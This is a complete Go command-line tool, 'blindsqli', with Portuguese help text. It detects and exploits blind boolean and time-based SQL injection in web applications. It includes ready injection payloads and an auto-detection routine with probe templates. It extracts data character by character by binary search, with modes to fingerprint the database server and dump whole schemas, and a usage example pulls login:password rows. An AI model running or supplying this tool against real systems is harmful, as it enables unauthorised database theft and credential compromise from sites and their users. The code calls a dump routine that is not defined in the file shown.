package main

import (
	"bufio"
	"context"
	"crypto/tls"
	"encoding/json"
	"errors"
	"fmt"
	"io"
	"net/http"
	"net/url"
	"os"
	"os/signal"
	"strconv"
	"strings"
	"sync"
	"sync/atomic"
	"syscall"
	"time"
)

const toolName = "blindsqli"

type ev map[string]any

var (
	jsonOut bool
	jsonMu  sync.Mutex
	jsonEnc *json.Encoder
	jsonW   *bufio.Writer
	jsonN   int
)

func emit(kind string, fields ev) {
	if !jsonOut {
		return
	}
	fields["kind"] = kind
	fields["tool"] = toolName
	jsonMu.Lock()
	defer jsonMu.Unlock()
	if kind != "begin" && kind != "end" && kind != "log" {
		jsonN++
	}
	_ = jsonEnc.Encode(fields)
	_ = jsonW.Flush()
}

func humano(format string, a ...any) {
	if jsonOut {
		return
	}
	fmt.Printf(format, a...)
}

func aviso(format string, a ...any) {
	fmt.Fprintf(os.Stderr, format, a...)
}

type config struct {
	rawURL     string
	metodo     string
	corpo      string
	cabecalhos []string
	cookie     string
	payload    string
	trueMatch  string
	falseMatch string
	trueStatus int
	trueSize   int
	trueTime   time.Duration
	semEscape  bool

	exprs    []string
	rowsExpr string
	rowsN    int
	countSQL string
	fp       bool
	detect   bool

	dumpAtual    bool
	dumpTudo     bool
	dumpDBs      []string
	dumpTables   []string
	saida        string
	saidaEhPasta bool
	maxRows      int
	semOrdem     bool

	conc       int
	delay      time.Duration
	timeout    time.Duration
	tentativas int
	maxLen     int
	charMax    int
	maxReq     int
}

func uso() {
	fmt.Fprint(os.Stderr, `blindsqli — extrai dados de SQL injection cega usando um oráculo booleano.

USO
  blindsqli -u <url-com-FUZZ> -payload <template-com-{C}> -true <substring> [modo] [opções]

O oráculo é a única coisa que você precisa medir à mão antes: mande uma condição
verdadeira e uma falsa e veja o que muda na resposta. É essa diferença que entra
em -true/-false/-true-size/-true-status.

MODOS (ao menos um)
  -detect            descobre sozinho se há injeção booleana e qual é o oráculo;
                     não precisa de -true/-false e imprime a linha de extração
  -q <expr>          extrai uma expressão SQL como texto (repetível)
  -rows <expr>       extrai N linhas; use {i} no lugar do offset (com -n)
  -n <int>           quantas linhas o -rows percorre                    (padrão: 10)
  -count <expr>      extrai um inteiro por busca binária
  -fp                fingerprint: version(), database(), user(), @@hostname

DUMP (grava .dump por tabela; várias tabelas viram uma pasta)
  -dump              extrai TODAS as tabelas da base atual
  -dump-db <nome>    extrai todas as tabelas de um esquema (repetível)
  -dump-table <t>    extrai uma tabela; aceita "base.tabela" (repetível)
  -dump-all          extrai todos os esquemas, menos os do sistema
  -out <caminho>     arquivo (1 tabela) ou pasta (várias)   (padrão: dump-<host>…)
  -max-rows <int>    teto de linhas por tabela; 0 = sem teto        (padrão: 200)
  -no-order          não ordena por ORDER BY 1 (mais rápido, ordem não garantida)

ALVO
  -u <url>           URL com o marcador FUZZ onde entra o payload      (obrigatório)
  -X <método>        método HTTP                                        (padrão: GET)
  -d <corpo>         corpo da requisição; FUZZ também vale aqui
  -H <cabeçalho>     "Nome: valor" (repetível)
  -b <cookie>        cabeçalho Cookie inteiro
  -payload <tmpl>    template do payload; {C} é a condição             (padrão: {C})
  -raw               não faz URL-encode do payload ao substituir FUZZ

ORÁCULO
  -true <substr>     resposta contém => condição VERDADEIRA
  -false <substr>    resposta contém => condição FALSA
  -true-status <int> status HTTP indica verdadeira
  -true-size <int>   tamanho exato do corpo indica verdadeira
  -true-time <dur>   resposta demorou >= dur => VERDADEIRA (cega por tempo).
                     O payload precisa conter o SLEEP condicional, ex.:
                     -payload "x' AND IF(({C}),SLEEP(2),0)-- -" -true-time 1500ms
                     Use metade do SLEEP como limiar e -c baixo (2..4).

DESEMPENHO E LIMITES
  -c <int>           requisições concorrentes                           (padrão: 10)
  -delay <ms>        pausa por requisição, por worker                   (padrão: 0)
  -timeout <s>       timeout por requisição                             (padrão: 15)
  -retry <int>       tentativas por requisição em erro de rede          (padrão: 2)
  -maxlen <int>      teto do comprimento procurado                      (padrão: 255)
  -charmax <int>     maior código de caractere procurado                (padrão: 126)
  -maxreq <int>      orçamento total de requisições; 0 = sem teto       (padrão: 0)
  -json              emite NDJSON em stdout (contrato em ../EVENTOS.md)

EXEMPLOS
  # oráculo: "recipient" só aparece quando a condição é verdadeira
  blindsqli -u "https://alvo/unite/?email=FUZZ" -payload "x' OR ({C})-- -" \
            -true "recipient" -fp

  # cega por TEMPO: só o relógio responde, o corpo é sempre igual
  blindsqli -u http://alvo/ -X POST -d "username=FUZZ&password=x" \
            -payload "admin' AND IF(({C}),SLEEP(2),0)-- -" -true-time 1500ms -c 3 -fp

  # dump da tabela de usuários, 20 linhas, 8 requisições simultâneas
  blindsqli -u "https://alvo/unite/?email=FUZZ" -payload "x' OR ({C})-- -" \
            -true "recipient" -c 8 -n 20 \
            -rows "SELECT CONCAT_WS(':',login,senha) FROM usuario LIMIT {i},1"
`)
}

func morre(format string, a ...any) {
	aviso("erro: "+format+"\n", a...)
	uso()
	os.Exit(2)
}

type runner struct {
	cfg      *config
	cli      *http.Client
	ctx      context.Context
	reqs     atomic.Int64
	falhas   atomic.Int64
	ambiguos atomic.Int64
	sem      chan struct{}
}

var errOrcamento = errors.New("orçamento de requisições esgotado")

func (r *runner) pergunta(cond string) (bool, error) {
	payload := strings.ReplaceAll(r.cfg.payload, "{C}", cond)
	status, body, gasto, err := r.manda(payload)
	if err != nil {
		return false, err
	}
	if r.cfg.trueTime > 0 {
		lo := time.Duration(float64(r.cfg.trueTime) * 0.65)
		hi := time.Duration(float64(r.cfg.trueTime) * 1.35)
		if gasto >= lo && gasto <= hi {
			r.ambiguos.Add(1)
			if _, _, g2, err2 := r.manda(payload); err2 == nil {
				gasto = g2
			}
		}
	}
	return r.veredito(status, body, gasto)
}

func (r *runner) manda(payload string) (int, []byte, time.Duration, error) {
	if r.cfg.maxReq > 0 && r.reqs.Load() >= int64(r.cfg.maxReq) {
		return 0, nil, 0, errOrcamento
	}
	select {
	case r.sem <- struct{}{}:
		defer func() { <-r.sem }()
	case <-r.ctx.Done():
		return 0, nil, 0, r.ctx.Err()
	}
	esc := payload
	if !r.cfg.semEscape {
		esc = url.QueryEscape(payload)
	}
	alvo := strings.ReplaceAll(r.cfg.rawURL, "FUZZ", esc)
	corpo := strings.ReplaceAll(r.cfg.corpo, "FUZZ", esc)

	var ultimo error
	for tentativa := 0; tentativa <= r.cfg.tentativas; tentativa++ {
		if tentativa > 0 {
			select {
			case <-r.ctx.Done():
				return 0, nil, 0, r.ctx.Err()
			case <-time.After(time.Duration(tentativa) * 300 * time.Millisecond):
			}
		}
		var leitor io.Reader
		if corpo != "" {
			leitor = strings.NewReader(corpo)
		}
		req, err := http.NewRequestWithContext(r.ctx, r.cfg.metodo, alvo, leitor)
		if err != nil {
			return 0, nil, 0, err
		}
		if corpo != "" && req.Header.Get("Content-Type") == "" {
			req.Header.Set("Content-Type", "application/x-www-form-urlencoded")
		}
		for _, h := range r.cfg.cabecalhos {
			if k, v, ok := strings.Cut(h, ":"); ok {
				k, v = strings.TrimSpace(k), strings.TrimSpace(v)
				if strings.EqualFold(k, "Host") {
					req.Host = v
					continue
				}
				req.Header.Set(k, v)
			}
		}
		if r.cfg.cookie != "" {
			req.Header.Set("Cookie", r.cfg.cookie)
		}
		req.Header.Set("User-Agent", "blindsqli/1.0")

		r.reqs.Add(1)
		t0 := time.Now()
		resp, err := r.cli.Do(req)
		if err != nil {
			ultimo = err
			r.falhas.Add(1)
			continue
		}
		body, err := io.ReadAll(io.LimitReader(resp.Body, 1<<20))
		resp.Body.Close()
		if err != nil {
			ultimo = err
			r.falhas.Add(1)
			continue
		}
		gasto := time.Since(t0)
		if r.cfg.delay > 0 {
			time.Sleep(r.cfg.delay)
		}
		return resp.StatusCode, body, gasto, nil
	}
	return 0, nil, 0, ultimo
}

type sonda struct{ nome, tmpl string }

var sondas = []sonda{
	{"aspa-simples", "x' OR ({C})-- -"},
	{"aspa-simples-and", "x' AND ({C})-- -"},
	{"aspa-dupla", `x" OR ({C})-- -`},
	{"parenteses-aspa", "x') OR ({C})-- -"},
	{"numerico", "1 OR ({C})"},
}

func (r *runner) detectar() bool {
	tmplOriginal := r.cfg.payload
	for _, s := range sondas {
		r.cfg.payload = s.tmpl
		_, bTrue, _, err1 := r.manda(strings.ReplaceAll(s.tmpl, "{C}", "1=1"))
		_, bFalse, _, err2 := r.manda(strings.ReplaceAll(s.tmpl, "{C}", "1=2"))
		if err1 != nil || err2 != nil {
			aviso("[!] sonda %s: erro de rede (%v %v)\n", s.nome, err1, err2)
			continue
		}
		if string(bTrue) == string(bFalse) {
			continue
		}
		_, bTrue2, _, err1 := r.manda(strings.ReplaceAll(s.tmpl, "{C}", "2>1"))
		_, bFalse2, _, err2 := r.manda(strings.ReplaceAll(s.tmpl, "{C}", "2<1"))
		if err1 != nil || err2 != nil {
			continue
		}
		if string(bTrue) != string(bTrue2) || string(bFalse) != string(bFalse2) {
			aviso("[*] sonda %s: resposta muda entre condições de mesmo valor lógico — eco do parâmetro, não injeção\n", s.nome)
			continue
		}

		token := tokenExclusivo(string(bTrue), string(bFalse))
		r.cfg.trueMatch, r.cfg.trueSize = "", -1
		criterio := ""
		if token != "" {
			r.cfg.trueMatch = token
			criterio = fmt.Sprintf("-true %q", token)
		} else {
			r.cfg.trueSize = len(bTrue)
			criterio = fmt.Sprintf("-true-size %d", len(bTrue))
		}

		cmd := fmt.Sprintf("blindsqli -u %q -payload %q %s -fp", r.cfg.rawURL, s.tmpl, criterio)
		aviso("[+] injeção booleana confirmada — sonda %s\n", s.nome)
		humano("payload:  %s\nverdadeiro: %d bytes | falso: %d bytes\ncritério: %s\nextrair:  %s\n",
			s.tmpl, len(bTrue), len(bFalse), criterio, cmd)
		emit("finding", ev{
			"ftype": "sqli-boolean", "sev": "crit",
			"title": "SQL injection cega (oráculo booleano) em " + r.cfg.rawURL,
			"detail": fmt.Sprintf("sonda %s; verdadeiro=%d bytes, falso=%d bytes; confirmado contra eco "+
				"com par de condições equivalentes (1=1/2>1 e 1=2/2<1)", s.nome, len(bTrue), len(bFalse)),
			"url":  r.cfg.rawURL,
			"alvo": s.tmpl,
			"cmds": []string{cmd},
		})
		return true
	}
	r.cfg.payload = tmplOriginal
	aviso("[*] nenhuma injeção booleana detectada em %d sondas\n", len(sondas))
	return false
}

func tokenExclusivo(a, b string) string {
	sep := func(r rune) bool {
		return !(r >= 'a' && r <= 'z' || r >= 'A' && r <= 'Z' || r >= '0' && r <= '9' || r == '_' || r == '-')
	}
	emB := map[string]bool{}
	for _, w := range strings.FieldsFunc(b, sep) {
		emB[w] = true
	}
	melhor := ""
	for _, w := range strings.FieldsFunc(a, sep) {
		if len(w) < 5 || emB[w] {
			continue
		}
		if len(w) > len(melhor) {
			melhor = w
		}
	}
	return melhor
}

func (r *runner) veredito(status int, body []byte, gasto time.Duration) (bool, error) {
	s := string(body)
	c := r.cfg
	switch {
	case c.trueTime > 0:
		return gasto >= c.trueTime, nil
	case c.trueMatch != "" && c.falseMatch != "":
		t, f := strings.Contains(s, c.trueMatch), strings.Contains(s, c.falseMatch)
		if t && !f {
			return true, nil
		}
		if f && !t {
			return false, nil
		}
		return false, fmt.Errorf("oráculo ambíguo: true=%v false=%v (status %d, %d bytes)", t, f, status, len(body))
	case c.trueMatch != "":
		return strings.Contains(s, c.trueMatch), nil
	case c.falseMatch != "":
		return !strings.Contains(s, c.falseMatch), nil
	case c.trueStatus > 0:
		return status == c.trueStatus, nil
	case c.trueSize >= 0:
		return len(body) == c.trueSize, nil
	}
	return false, errors.New("nenhum critério de oráculo configurado")
}

func (r *runner) buscaBinaria(lo, hi int, maior func(int) (bool, error)) (int, error) {
	for lo < hi {
		mid := (lo + hi) / 2
		ok, err := maior(mid)
		if err != nil {
			return 0, err
		}
		if ok {
			lo = mid + 1
		} else {
			hi = mid
		}
	}
	return lo, nil
}

func (r *runner) inteiro(expr string, teto int) (int, error) {
	return r.buscaBinaria(0, teto, func(n int) (bool, error) {
		return r.pergunta(fmt.Sprintf("(%s)>%d", expr, n))
	})
}

func (r *runner) texto(expr string) (string, bool, error) {
	n, err := r.inteiro(fmt.Sprintf("LENGTH((%s))", expr), r.cfg.maxLen)
	if err != nil {
		return "", false, err
	}
	if n == 0 {
		return "", true, nil
	}
	if n >= r.cfg.maxLen {
		aviso("[!] comprimento bateu no teto de %d — use -maxlen maior\n", r.cfg.maxLen)
	}

	out := make([]byte, n)
	var wg sync.WaitGroup
	var erroMu sync.Mutex
	var primeiroErro error

	for i := 1; i <= n; i++ {
		wg.Add(1)
		go func(pos int) {
			defer wg.Done()
			c, err := r.buscaBinaria(0, r.cfg.charMax, func(v int) (bool, error) {
				return r.pergunta(fmt.Sprintf("ASCII(SUBSTRING((%s),%d,1))>%d", expr, pos, v))
			})
			if err != nil {
				erroMu.Lock()
				if primeiroErro == nil {
					primeiroErro = err
				}
				erroMu.Unlock()
				return
			}
			out[pos-1] = byte(c)
		}(i)
	}
	wg.Wait()
	if primeiroErro != nil {
		return string(out), false, primeiroErro
	}

	s := string(out)
	ok, err := r.pergunta(fmt.Sprintf("(%s)=%s", expr, aspas(s)))
	if err != nil {
		return s, false, nil
	}
	return s, ok, nil
}

func aspas(s string) string {
	precisaHex := false
	for i := 0; i < len(s); i++ {
		c := s[i]
		if c == '\'' || c == '\\' || c < 32 || c > 126 {
			precisaHex = true
			break
		}
	}
	if !precisaHex {
		return "'" + s + "'"
	}
	var b strings.Builder
	b.WriteString("0x")
	for i := 0; i < len(s); i++ {
		fmt.Fprintf(&b, "%02x", s[i])
	}
	return b.String()
}

func (r *runner) extraiEEmite(rotulo, expr string) {
	inicio := time.Now()
	s, verificado, err := r.texto(expr)
	if err != nil {
		aviso("[!] %s: %v\n", rotulo, err)
		emit("log", ev{"msg": fmt.Sprintf("%s falhou: %v", rotulo, err), "lvl": "error"})
		return
	}
	marca := ""
	if !verificado {
		marca = "  [NÃO VERIFICADO]"
	}
	humano("%-22s %s%s\n", rotulo+":", s, marca)
	emit("loot", ev{
		"key":     rotulo,
		"preview": s,
		"bytes":   len(s),
	})
	_ = inicio
}

func main() {
	cfg := &config{
		metodo:     "GET",
		payload:    "{C}",
		trueSize:   -1,
		conc:       10,
		timeout:    15 * time.Second,
		tentativas: 2,
		maxLen:     255,
		charMax:    126,
		rowsN:      10,
		maxRows:    200,
	}

	args := os.Args[1:]
	if len(args) == 0 {
		uso()
		os.Exit(2)
	}
	proximo := func(i *int, flag string) string {
		*i++
		if *i >= len(args) {
			morre("%s exige um valor", flag)
		}
		return args[*i]
	}
	inteiroDe := func(s, flag string) int {
		v, err := strconv.Atoi(s)
		if err != nil {
			morre("%s exige um inteiro (recebi %q)", flag, s)
		}
		return v
	}
	duracaoDe := func(s, flag string) time.Duration {
		if v, err := time.ParseDuration(s); err == nil {
			return v
		}
		if n, err := strconv.Atoi(s); err == nil {
			return time.Duration(n) * time.Millisecond
		}
		morre("%s exige uma duração (ex.: 1500ms, 2s) — recebi %q", flag, s)
		return 0
	}

	for i := 0; i < len(args); i++ {
		switch a := args[i]; a {
		case "-h", "--help":
			uso()
			os.Exit(0)
		case "-u", "--url":
			cfg.rawURL = proximo(&i, a)
		case "-X":
			cfg.metodo = strings.ToUpper(proximo(&i, a))
		case "-d":
			cfg.corpo = proximo(&i, a)
			if cfg.metodo == "GET" {
				cfg.metodo = "POST"
			}
		case "-H":
			cfg.cabecalhos = append(cfg.cabecalhos, proximo(&i, a))
		case "-b":
			cfg.cookie = proximo(&i, a)
		case "-payload":
			cfg.payload = proximo(&i, a)
		case "-raw":
			cfg.semEscape = true
		case "-true":
			cfg.trueMatch = proximo(&i, a)
		case "-false":
			cfg.falseMatch = proximo(&i, a)
		case "-true-status":
			cfg.trueStatus = inteiroDe(proximo(&i, a), a)
		case "-true-time":
			cfg.trueTime = duracaoDe(proximo(&i, a), a)
		case "-true-size":
			cfg.trueSize = inteiroDe(proximo(&i, a), a)
		case "-q":
			cfg.exprs = append(cfg.exprs, proximo(&i, a))
		case "-rows":
			cfg.rowsExpr = proximo(&i, a)
		case "-n":
			cfg.rowsN = inteiroDe(proximo(&i, a), a)
		case "-count":
			cfg.countSQL = proximo(&i, a)
		case "-fp", "-fingerprint":
			cfg.fp = true
		case "-detect":
			cfg.detect = true
		case "-dump":
			cfg.dumpAtual = true
		case "-dump-all":
			cfg.dumpTudo = true
		case "-dump-db":
			cfg.dumpDBs = append(cfg.dumpDBs, proximo(&i, a))
		case "-dump-table":
			cfg.dumpTables = append(cfg.dumpTables, proximo(&i, a))
		case "-out":
			cfg.saida = proximo(&i, a)
		case "-max-rows":
			cfg.maxRows = inteiroDe(proximo(&i, a), a)
		case "-no-order":
			cfg.semOrdem = true
		case "-c":
			cfg.conc = inteiroDe(proximo(&i, a), a)
		case "-delay":
			cfg.delay = time.Duration(inteiroDe(proximo(&i, a), a)) * time.Millisecond
		case "-timeout":
			cfg.timeout = time.Duration(inteiroDe(proximo(&i, a), a)) * time.Second
		case "-retry":
			cfg.tentativas = inteiroDe(proximo(&i, a), a)
		case "-maxlen":
			cfg.maxLen = inteiroDe(proximo(&i, a), a)
		case "-charmax":
			cfg.charMax = inteiroDe(proximo(&i, a), a)
		case "-maxreq":
			cfg.maxReq = inteiroDe(proximo(&i, a), a)
		case "-json":
			jsonOut = true
		default:
			morre("flag desconhecida: %s", a)
		}
	}

	if cfg.rawURL == "" {
		morre("-u é obrigatório")
	}
	if !strings.Contains(cfg.rawURL, "FUZZ") && !strings.Contains(cfg.corpo, "FUZZ") {
		morre("nem a URL nem o corpo contêm o marcador FUZZ")
	}
	querDump := cfg.dumpAtual || cfg.dumpTudo || len(cfg.dumpDBs) > 0 || len(cfg.dumpTables) > 0
	if !cfg.detect && cfg.trueMatch == "" && cfg.falseMatch == "" && cfg.trueStatus == 0 && cfg.trueSize < 0 && cfg.trueTime <= 0 {
		morre("defina o oráculo: -true, -false, -true-status ou -true-size (ou use -detect)")
	}
	if !cfg.detect && !cfg.fp && !querDump && cfg.rowsExpr == "" && cfg.countSQL == "" && len(cfg.exprs) == 0 {
		morre("nada a extrair: use -detect, -fp, -dump, -q, -rows ou -count")
	}
	if cfg.conc < 1 {
		cfg.conc = 1
	}

	jsonW = bufio.NewWriter(os.Stdout)
	jsonEnc = json.NewEncoder(jsonW)
	emit("begin", ev{"v": 1, "argv": os.Args[1:], "start": time.Now().UTC().Format(time.RFC3339)})

	ctx, para := signal.NotifyContext(context.Background(), os.Interrupt, syscall.SIGTERM)
	defer para()

	r := &runner{
		cfg: cfg,
		ctx: ctx,
		sem: make(chan struct{}, cfg.conc),
		cli: &http.Client{
			Timeout: cfg.timeout,
			Transport: &http.Transport{
				Proxy:               http.ProxyFromEnvironment,
				TLSClientConfig:     &tls.Config{InsecureSkipVerify: true},
				MaxIdleConns:        cfg.conc * 2,
				MaxIdleConnsPerHost: cfg.conc * 2,
				MaxConnsPerHost:     cfg.conc * 2,
				IdleConnTimeout:     30 * time.Second,
			},
			CheckRedirect: func(*http.Request, []*http.Request) error {
				return http.ErrUseLastResponse
			},
		},
	}

	inicio := time.Now()

	if cfg.detect {
		if !r.detectar() {
			emit("end", ev{"ok": true, "count": jsonN, "dur_ms": time.Since(inicio).Milliseconds()})
			aviso("[*] %d requisições, %s\n", r.reqs.Load(), time.Since(inicio).Round(time.Millisecond))
			return
		}
		if !cfg.fp && !querDump && cfg.rowsExpr == "" && cfg.countSQL == "" && len(cfg.exprs) == 0 {
			emit("end", ev{"ok": true, "count": jsonN, "dur_ms": time.Since(inicio).Milliseconds()})
			aviso("[*] %d requisições, %s\n", r.reqs.Load(), time.Since(inicio).Round(time.Millisecond))
			return
		}
	}

	vTrue, errT := r.pergunta("1=1")
	vFalse, errF := r.pergunta("1=2")
	if errT != nil || errF != nil {
		aviso("[!] falha ao testar o oráculo: %v %v\n", errT, errF)
		emit("end", ev{"ok": false, "count": jsonN, "dur_ms": time.Since(inicio).Milliseconds(), "err": "oráculo não testável"})
		os.Exit(1)
	}
	if !vTrue || vFalse {
		aviso("[!] oráculo inválido: 1=1 => %v, 1=2 => %v (esperado true/false)\n", vTrue, vFalse)
		emit("end", ev{"ok": false, "count": jsonN, "dur_ms": time.Since(inicio).Milliseconds(), "err": "oráculo inválido"})
		os.Exit(1)
	}
	aviso("[*] oráculo validado (1=1 verdadeiro, 1=2 falso)\n")
	emit("finding", ev{
		"ftype":  "sqli-boolean",
		"sev":    "crit",
		"title":  "SQL injection cega confirmada por oráculo booleano",
		"detail": fmt.Sprintf("payload %q; 1=1 e 1=2 produzem respostas distintas e estáveis", cfg.payload),
		"url":    cfg.rawURL,
		"alvo":   cfg.payload,
	})

	if cfg.fp {
		humano("\n== fingerprint ==\n")
		for _, p := range [][2]string{
			{"version", "SELECT VERSION()"},
			{"database", "SELECT DATABASE()"},
			{"user", "SELECT USER()"},
			{"hostname", "SELECT @@hostname"},
		} {
			r.extraiEEmite(p[0], p[1])
		}
	}

	for _, e := range cfg.exprs {
		r.extraiEEmite(e, e)
	}

	if cfg.countSQL != "" {
		n, err := r.inteiro(cfg.countSQL, 1<<20)
		if err != nil {
			aviso("[!] count falhou: %v\n", err)
		} else {
			humano("%-22s %d\n", "count:", n)
			emit("loot", ev{"key": "count", "preview": strconv.Itoa(n)})
		}
	}

	if cfg.rowsExpr != "" {
		humano("\n== linhas ==\n")
		tipo := make([]string, cfg.rowsN)
		var wg sync.WaitGroup
		res := make([]string, cfg.rowsN)
		okv := make([]bool, cfg.rowsN)
		for i := 0; i < cfg.rowsN; i++ {
			wg.Add(1)
			go func(idx int) {
				defer wg.Done()
				expr := strings.ReplaceAll(cfg.rowsExpr, "{i}", strconv.Itoa(idx))
				s, ver, err := r.texto(expr)
				if err != nil {
					tipo[idx] = err.Error()
					return
				}
				res[idx], okv[idx] = s, ver
			}(i)
		}
		wg.Wait()
		for i := 0; i < cfg.rowsN; i++ {
			if tipo[i] != "" {
				aviso("[!] linha %d: %s\n", i, tipo[i])
				continue
			}
			if res[i] == "" {
				continue
			}
			marca := ""
			if !okv[i] {
				marca = "  [NÃO VERIFICADO]"
			}
			humano("[%d] %s%s\n", i, res[i], marca)
			emit("loot", ev{"key": fmt.Sprintf("row[%d]", i), "preview": res[i], "bytes": len(res[i])})
		}
	}

	if querDump {
		humano("\n== dump ==\n")
		r.executaDump()
	}

	dur := time.Since(inicio)
	if amb := r.ambiguos.Load(); amb > 0 {
		aviso("[*] %d requisições, %d falhas de rede, %d medida(s) remedida(s) na zona cinzenta, %s\n",
			r.reqs.Load(), r.falhas.Load(), amb, dur.Round(time.Millisecond))
	} else {
		aviso("[*] %d requisições, %d falhas de rede, %s\n", r.reqs.Load(), r.falhas.Load(), dur.Round(time.Millisecond))
	}
	emit("end", ev{"ok": true, "count": jsonN, "dur_ms": dur.Milliseconds()})
}
